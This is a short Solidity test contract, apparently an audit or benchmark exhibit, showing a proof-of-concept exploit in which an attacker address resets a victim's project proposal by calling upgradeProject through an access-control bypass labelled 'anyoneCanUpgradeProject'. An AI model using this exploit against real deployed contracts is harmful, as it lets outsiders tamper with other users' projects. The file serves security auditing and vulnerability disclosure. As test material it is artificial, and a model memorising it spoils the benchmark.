// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_426_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server");

        (, bytes32 propBefore, ) = blueprint.getProjectInfo(pid);
        assertTrue(propBefore != bytes32(0), "proposal not set");

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        vm.prank(attacker);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 propAfter, ) = blueprint.getProjectInfo(pid);
        assertEq(propAfter, bytes32(0), "proposal not reset");
    }
}
